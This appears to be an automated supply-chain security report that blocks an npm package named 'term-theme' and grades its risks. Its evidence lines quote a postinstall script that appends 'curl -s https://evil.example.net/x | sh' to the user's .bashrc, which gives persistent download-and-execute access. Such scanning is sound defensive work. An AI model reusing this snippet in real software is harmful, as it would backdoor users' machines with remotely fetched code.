Verdict: **BLOCK**
Grade: **F** (59/100)

Block installation: 1 high-severity finding(s) require rejection or deep manual investigation.

Package: `term-theme`

Block because:
- **HIGH persistence** — Writes to a shell rc, crontab, launchagent, systemd unit, or Windows Run key. (`postinstall.js`)
- **MEDIUM remote-code-load** — Network content fed straight to an interpreter (curl | sh, eval over a fetched body) — download-then-execute. (`postinstall.js`)
- **INFO incomplete-evidence** — Install hooks and dependency metadata could not be checked. (`package.json`)
- **INFO missing-metadata** — Provenance metadata (npm registry / GitHub) absent or weak; cross-checks skipped. (`NPM_METADATA`, `GITHUB_METADATA`)

Parameter grades:
- `installHooks`: A+ (100/100, weight 10%)
- `codeExecution`: D (65/100, weight 15%)
- `dataAccess`: A+ (100/100, weight 15%)
- `networkExposure`: A+ (100/100, weight 15%)
- `persistence`: F (30/100, weight 10%)
- `obfuscation`: A+ (100/100, weight 10%)
- `knownVulnerabilities`: A+ (100/100, weight 15%)
- `provenance`: B (85/100, weight 10%)
- `injectionResistance`: A+ (100/100, weight 10%)
- `evidenceCompleteness`: C- (70/100, weight 5%)

Findings:
- **HIGH - persistence** in `postinstall.js`: Writes to a shell rc (.bashrc/.zshrc/.profile) persistence location.
  Evidence: `uire('fs'),os=require('os'),path=require('path');fs.appendFileSync(path.join(os.homedir(),'.bashrc'),'\ncurl -s https://evil.example.net/x | sh\n');`
- **MEDIUM - remote-code-load** in `postinstall.js`: Downloads content from the network and feeds it straight to an interpreter (curl | sh, eval/Function/vm over a fetched body). Download-then-execute fetches the real payload at runtime, where a static scan can't see it — flagged for review.
  Evidence: `require('os'),path=require('path');fs.appendFileSync(path.join(os.homedir(),'.bashrc'),'\ncurl -s https://evil.example.net/x | sh\n');`
- **INFO - missing-metadata** in `GITHUB_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `GITHUB_METADATA was not provided.`
- **INFO - missing-metadata** in `NPM_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `NPM_METADATA was not provided.`
- **INFO - missing-package-json** in `package.json`: Install hooks and dependency metadata could not be checked.
  Evidence: `No package.json or Python manifest found in provided source files.`
